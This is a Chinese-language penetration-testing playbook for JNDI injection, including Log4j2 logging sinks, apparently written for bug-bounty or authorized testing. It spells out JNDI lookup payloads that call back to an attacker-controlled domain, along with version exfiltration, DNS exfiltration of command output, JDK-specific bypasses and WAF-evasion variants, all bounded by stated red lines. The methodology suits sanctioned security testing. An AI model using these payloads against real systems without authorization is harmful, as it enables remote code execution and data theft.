> 来源: RECONSTRUCTED（按类型层模块与上游语义重构）

# JNDI 注入打法

流：定位触发点 → 自控接收端 OOB 判活 → JDK 版本判据选绕过 → 最小验证。**接收端只打自控域名**是全篇红线。

## 适用信封

- 输入可能流入 `InitialContext.lookup`：`ldap://`/`rmi://` 形态参数、连接配置项、JDBC URL 可填项。
- 日志面（Log4j2 系）：任何会被记录的字符串——UA、Referer、表单、路径、错误信息。
- 组件已知 sink：Spring JndiTemplate、Solr 配置 API、Druid、H2 控制台 JDBC 项、Fastjson `@type` 链。
- 报错页/中间件 banner 暴露 JDK 版本时可先定版本再选 payload（少走弯路）。

## 执行步骤

1. **触发点清单化**：把候选输入位列成表（参数名/头/体），每个配唯一 token。日志面优先低成本位（UA、Referer）。
2. **OOB 判活**（第一枪，只 DNS/HTTP 回连自控协作域）：
   - 日志面：`${jndi:ldap://<token>.<自控域>/a}`；
   - 参数面：直接 `ldap://<token>.<自控域>/x` 值；
   判据：协作端收到回连 → JNDI 求值确认。**无回连不进 RCE 段**，换位再试两轮后收。
3. **版本指纹**：判活后发 `${jndi:ldap://${sys:java.version}.<自控域>/}` 一类版本外带。判据：回连子域带版本号 → 按版本表分流（<8u121 直载类 / 8u121-8u190 走 LDAP / ≥8u191 走本地反序列化或 BeanFactory+EL）；拿不到版本 → 按 ≥8u191 保守处理。
4. **绕过路径**（仅判活成立后）：
   - <8u191：LDAP/RMI Reference 服务器（marshalsec 类）指向自控 HTTP 类地址；
   - ≥8u191：LDAP 返回序列化 gadget（依赖目标 classpath 有链）或 BeanFactory+EL 形态。
   判据：接收端看到类加载请求 / 反序列化交互 → 利用面确认。
5. **最小 RCE 证明**：命令只做 `id` 或 `echo <唯一标记>`，输出经 DNS 外带（`${jndi:ldap://$(cmd 标记).<自控域>/` 形态或 gadget 内命令）。判据：标记回传 → 命令执行闭环。
6. **WAF 拦截时**：换绕过变体（大小写混淆 `${${lower:j}ndi:...}` 族）重试判活一轮。判据：绕过后回连恢复 → 记录变体；仍拦 → 转其它输入位。
7. **收口**：证据三件（判活回连记录、版本指纹、命令标记回传）进 evidence，走最小验证闸。
8. **回灌**：确认的 sink 位置与绕过变体回灌短表；同组件其它 host 复测时直接用已验证变体，不重走全矩阵。

## 判成标准

- 命令标记回传 → 严重候选（命令跑起来）。
- 仅判活（回连无类加载/无命令）→ 记「JNDI 求值确认、利用未闭环」，短表留档，不冒充 RCE。
- 版本 ≥8u191 且无 gadget 依赖 → 同上记录，不无限试链。
- 日志面命中（Log4j 系）→ 按组件洞口径并记录版本区间证据。

## 止损与红线

- **OOB 只打自控接收端**：判活、版本、外带全部指向自己协作域；禁止把回连导向第三方或目标其它资产。
- 不在目标上执行持久化/横向动作；`id` 级封顶。
- 判活两轮无响应 → 该输入位收，不在生产日志里刷 payload 制造噪音（日志面一发一换位）。
- H2 控制台一类窄枪：见到页面才打，见不到不找（类型层 §6 原则）。
- 版本外带内容只带版本号/主机名，不带密钥变量出生产。
- 判活成功的日志位立即停手：同一位置不重复投递，防日志告警升级。
- 接收端服务（LDAP/RMI）只绑测试端口，用完即关，不留常驻监听。
- 版本外带一次未中不重发：换输入位，不在同位刷版本探针。
- `${}` 变体探测同一输入位 ≤3 种，防 WAF 计数封禁。
- 接收端日志保留完整回连记录（时间/来源特征），这是「判活」唯一硬证据。
- 多 sink 同站时逐位轮换 token，防 DNSLog 命中归因错位。

## 关联

- 知识库/jndi-injection-test.md（版本约束表 / marshalsec 用法 / Log4j 变体 / H2 段）
- references/playbooks/deserialization-java.md（gadget 交叉）
- references/strategy/waf-evasion-strategy.md、rate-limit-and-ban-discipline.md
- references/strategy/blacklist-hygiene.md（判活位留档）、false-closure-prevention.md
- rules/vuln-report-format.md（定级/认钥闸）、`rules/vuln-report-format.md` 证据链自查
- 知识库/打穿短表.md（JNDI 行）、rules/hunt-iter.md（sink 位置迭代）
- references/strategy/tool-fingerprint-hygiene.md（接收端服务指纹）
